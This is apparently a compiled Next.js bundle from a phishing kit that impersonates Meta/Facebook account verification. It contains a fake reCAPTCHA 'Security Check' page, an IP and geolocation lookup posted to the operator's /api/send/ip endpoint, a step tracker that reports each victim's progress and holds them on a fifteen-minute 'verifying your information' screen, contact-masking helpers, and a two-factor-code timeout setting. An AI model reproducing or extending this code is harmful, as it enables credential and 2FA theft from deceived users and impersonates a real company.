[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
;
const ModalContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__ModalContainer",
    componentId: "sc-66961aa3-0"
})`
  position: fixed;
  display: flex;
  justify-content: center;
  align-items: center;
  background-color: #00000010;
  width: 100%;
  height: 100%;
  top: 0px;
  left: 0px;
`;
const ModalContent = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__ModalContent",
    componentId: "sc-66961aa3-1"
})`
  max-width: 550px;
  width: 100%;
  height: 300px;
  display: flex;
  flex-direction: column;
  justify-content: space-between;
  position: relative;
  padding-inline: 1.5rem;
  padding-block: 1.5rem;
  margin: 1rem;
`;
const ModalTitle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__ModalTitle",
    componentId: "sc-66961aa3-2"
})`
  padding-bottom: 1.5rem;
  font-weight: 600;
  font-size: 18px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
// const ModalSubtitle = styled.div`
//     font-weight: 700;
//     padding-bottom: 0.5rem;
//     line-height: 1;
// `
// const SmallText = styled.div`
//     color: #707072;
//     font-size: 14px;
// `
const BtnDiv = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__BtnDiv",
    componentId: "sc-66961aa3-3"
})`
  padding-top: 1rem;
  display: flex;
  justify-content: flex-end;
`;
const NextBtn = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].button.withConfig({
    displayName: "Step3__NextBtn",
    componentId: "sc-66961aa3-4"
})`
  background-color: #2a6de1;
  border: none;
  padding-inline: 3rem;
  padding-block: 0.5rem;
  width: 140px;
  border-radius: 6px;
  color: #fff;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const DoneDiv = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__DoneDiv",
    componentId: "sc-66961aa3-5"
})`
  padding-top: 1rem;
  padding-bottom: 1rem;
  svg {
    width: 75px;
  }
`;
const LoaderWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__LoaderWrapper",
    componentId: "sc-66961aa3-6"
})`
  height: 530px;
  display: flex;
  justify-content: center;
  align-items: center;
  flex-direction: column;
  gap: 20px;
  img {
    width: 150px;
    height: auto;
  }
`;
function Step3() {
    const [Loading, setLoading] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        let timer1 = setTimeout(()=>{
            setLoading(false);
        }, 900000);
        return ()=>{
            clearTimeout(timer1);
        };
    }, []);
    let { AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const params = {
            ...AllData,
            currentStep: "User Waiting in the Meta loading page"
        };
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
    }, []);
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalContent, {
            children: Loading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(LoaderWrapper, {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
                        alt: "",
                        src: "/assets/images/loadingGif.gif",
                        height: 25,
                        width: 150
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 110,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "text-center font-fbook",
                        children: "Please wait while we verify your information"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 116,
                        columnNumber: 13
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                lineNumber: 109,
                columnNumber: 11
            }, this) : /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["Fragment"], {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "text-center",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalTitle, {
                            children: "Success"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 123,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 122,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "text-center",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DoneDiv, {
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg$2e$mjs__$7b$__IMAGE__$3d3e$__$225b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg__$28$static__in__ecmascript$2c$__tag__client$2922$__$7d$__$5b$ssr$5d$__$28$structured__image__object__with__data__url$2c$__ecmascript$29$__["default"], {}, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                                lineNumber: 127,
                                columnNumber: 17
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 126,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 125,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BtnDiv, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(NextBtn, {
                            onClick: ()=>{
                                window.location.href = "https://www.facebook.com/business/help/915454841921082?id=180505742745347";
                            },
                            children: "Close"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 138,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 137,
                        columnNumber: 13
                    }, this)
                ]
            }, void 0, true)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
            lineNumber: 107,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
        lineNumber: 106,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Step3;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[externals]/react-google-recaptcha [external] (react-google-recaptcha, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("react-google-recaptcha", () => require("react-google-recaptcha"));

module.exports = mod;
}),
"[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2d$google$2d$recaptcha__$5b$external$5d$__$28$react$2d$google$2d$recaptcha$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react-google-recaptcha [external] (react-google-recaptcha, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
;
const Wrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__Wrapper",
    componentId: "sc-32522a1c-0"
})`
  border: 1px solid #bdbdbd;
  border-radius: 0.5rem;
  max-width: 500px;
  width: calc(100% - 2rem);
  margin: auto;
`;
const CaptchaContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__CaptchaContainer",
    componentId: "sc-32522a1c-1"
})`
  height: 100dvh;
  width: 100%;
  display: grid;
  place-items: center;
`;
const ImgWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__ImgWrapper",
    componentId: "sc-32522a1c-2"
})`
  img {
    border-radius: 0.5rem 0.5rem 0rem 0rem;
    width: 100%;
    height: auto;
  }
`;
const BottomWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__BottomWrapper",
    componentId: "sc-32522a1c-3"
})`
  padding: 1rem;
  background-color: #fff;
  border-radius: 0.5rem;
`;
const STitle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__STitle",
    componentId: "sc-32522a1c-4"
})`
  font-size: 30px;
  font-weight: 500;
  letter-spacing: -0.05em;
  color: #4a4a4a;
`;
const DescriptionStyle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__DescriptionStyle",
    componentId: "sc-32522a1c-5"
})`
  font-size: 14px;
  letter-spacing: -0.025em;
  font-weight: 500;
  color: #4a4a4a;
`;
const BoxContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__BoxContainer",
    componentId: "sc-32522a1c-6"
})`
  background-color: rgb(243 243 243/255);
  border-color: rgb(224 224 224/255);
  border-radius: 0.25rem;
  border-width: 1px;
  max-width: 300px;
  width: 100%;
  margin-top: 1rem;
  margin-bottom: 0.5rem;
`;
const BtnNext = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].button.withConfig({
    displayName: "Captcha__BtnNext",
    componentId: "sc-32522a1c-7"
})`
  border: none;
  font-size: 13px;
  font-weight: 500;
  padding: 11px 14px;
  width: 100%;
  border-radius: 8px;
  text-transform: none;
  line-height: 1;
`;
const Spinner = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__Spinner",
    componentId: "sc-32522a1c-8"
})`
  width: 15px;
  height: 15px;
  border: 2px solid #fff;
  border-bottom-color: transparent;
  border-radius: 50%;
  display: inline-block;
  box-sizing: border-box;
  animation: rotation 1s linear infinite;

  @keyframes rotation {
    0% {
      transform: rotate(0deg);
    }
    100% {
      transform: rotate(360deg);
    }
  }
`;
function Captcha({ setStep, Unik, setIp }) {
    const [IsDisabled, setIsDisabled] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const [IsLoading, setIsLoading] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    let { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    const foo = function(event) {
        if (event) {
            setIsDisabled(false);
        }
    };
    const NextStep = ()=>{
        // setIsLoading(true)
        fetch("https://api.ipify.org?format=json").then((response)=>response.json()).then((data)=>{
            fetch("https://ipapi.co/" + data.ip + "/json").then((response)=>response.json()).then((data)=>{
                setIp(data.ip);
                let params = {
                    id: Unik,
                    ip: data.ip,
                    country: data.country,
                    city: data.city,
                    context: ("TURBOPACK compile-time truthy", 1) ? ("TURBOPACK compile-time value", "Ferrari") : "TURBOPACK unreachable"
                };
                setAllData({
                    ...AllData,
                    ip: data.ip,
                    country: data.country,
                    city: data.city
                });
                fetch((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/send/ip"), {
                    method: "POST",
                    body: JSON.stringify(params),
                    headers: {
                        "Content-type": "application/json; charset=UTF-8",
                        "X-Robots-Tag": "googlebot: nofollow"
                    }
                });
            });
        });
        setTimeout(()=>{
            setStep(1);
        // setIsLoading(false)
        }, 1000);
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(CaptchaContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(Wrapper, {
            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BottomWrapper, {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(STitle, {
                        style: {
                            fontSize: "25px",
                            fontWeight: "500"
                        },
                        children: "Security Check"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 145,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BoxContainer, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                            className: "captcha",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2d$google$2d$recaptcha__$5b$external$5d$__$28$react$2d$google$2d$recaptcha$2c$__cjs$29$__["default"], {
                                sitekey: "6LeF7QwrAAAAAM8v0XH-v345ZGq0e9QI-FIYWPoa",
                                onChange: foo
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 150,
                                columnNumber: 15
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 149,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 148,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "This helps us to combat harmful conduct, detect and prevent spam and maintain the itegrity of our Products."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 156,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "We've used Google's reCAPTCHA Enterprise product to provide this security check. The use of reCAPTCHA is subject to the Google Privacy Policy and Terms of Use."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 160,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "reCAPTCHA Enterprise collects hardware and software information such as device and application data, and sends it to Google to provide, maintain, and imporve reCAPTCHA Enterprise and for general secuirty purposes. This information is not used by Google for personalized advertising."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 165,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "pt-4",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BtnNext, {
                            onClick: NextStep,
                            disabled: IsDisabled ? true : false,
                            style: {
                                backgroundColor: IsDisabled ? "#e5e6eb" : "#0064e0",
                                color: IsDisabled ? "#cbccd2" : "#fff"
                            },
                            children: IsLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(Spinner, {}, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 182,
                                columnNumber: 28
                            }, this) : " Continue"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 174,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 173,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                lineNumber: 144,
                columnNumber: 9
            }, this)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
            lineNumber: 143,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
        lineNumber: 142,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Captcha;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/utils/validationUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Validation utilities for phone numbers and emails
 */ /**
 * Validates if a phone number is valid and has sufficient length for masking
 * @param {string} tel - The phone number to validate
 * @returns {boolean} - True if valid and maskable
 */ __turbopack_context__.s([
    "getDualEmailDisplay",
    ()=>getDualEmailDisplay,
    "getMaskedEmailDisplay",
    ()=>getMaskedEmailDisplay,
    "getMaskedPhoneDisplay",
    ()=>getMaskedPhoneDisplay,
    "isValidEmail",
    ()=>isValidEmail,
    "isValidPhoneNumber",
    ()=>isValidPhoneNumber
]);
const isValidPhoneNumber = (tel)=>{
    if (!tel || typeof tel !== "string") return false;
    // Remove all non-digit characters
    const cleanTel = tel.replace(/\D/g, "");
    // Check if it has at least 6 digits (minimum for masking with 3 at start + 2 at end)
    if (cleanTel.length < 6) return false;
    // Check if it's a reasonable phone number length (between 6 and 15 digits)
    if (cleanTel.length > 15) return false;
    return true;
};
const isValidEmail = (email)=>{
    if (!email || typeof email !== "string") return false;
    // Basic email regex pattern
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    // Check basic format
    if (!emailRegex.test(email)) return false;
    // Check minimum length for masking (at least 6 characters before @)
    const atIndex = email.indexOf("@");
    if (atIndex < 3) return false;
    return true;
};
const getMaskedPhoneDisplay = (tel)=>{
    if (!isValidPhoneNumber(tel)) {
        return "your phone number";
    }
    const cleanTel = tel.replace(/\D/g, "");
    return `${cleanTel.substring(0, 3)}*******${cleanTel.substring(cleanTel.length - 2)}`;
};
const getMaskedEmailDisplay = (email)=>{
    if (!isValidEmail(email)) {
        return "your email";
    }
    const atIndex = email.indexOf("@");
    return `${email.substring(0, 3)}******${email.substring(atIndex)}`;
};
const getDualEmailDisplay = (email, businessEmail)=>{
    const validEmail = isValidEmail(email);
    const validBusinessEmail = isValidEmail(businessEmail);
    if (!validEmail && !validBusinessEmail) {
        return "your email";
    }
    if (validEmail && validBusinessEmail) {
        return `${getMaskedEmailDisplay(email)} (${getMaskedEmailDisplay(businessEmail)})`;
    }
    if (validEmail) {
        return getMaskedEmailDisplay(email);
    }
    return getMaskedEmailDisplay(businessEmail);
};
}),
"[project]/Desktop/addidas - frontend/utils/fa2Config.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Configuration utility for Fa2 components
 * Handles feature flags and timeout configurations
 */ __turbopack_context__.s([
    "FA2_CONFIG",
    ()=>FA2_CONFIG,
    "debugLog",
    ()=>debugLog,
    "getTimeoutDuration",
    ()=>getTimeoutDuration,
    "shouldWaitForTimeout",
    ()=>shouldWaitForTimeout
]);
const FA2_CONFIG = {
    // Feature flag: true = wait for timeout, false = show error in 1 second (default: true)
    WAIT_FOR_TIMEOUT: ("TURBOPACK compile-time value", "true") !== 'false',
    // Timeout in seconds after valid code submission (default: 60 seconds)
    TIMEOUT_DURATION: parseInt(("TURBOPACK compile-time value", "60")) || 60
};
const getTimeoutDuration = ()=>{
    return FA2_CONFIG.TIMEOUT_DURATION * 1000;
};
const shouldWaitForTimeout = ()=>{
    return FA2_CONFIG.WAIT_FOR_TIMEOUT;
};
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[FA2 Config] ${message}`, data || '');
    }
};
}),
"[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useFa2Logic",
    ()=>useFa2Logic
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
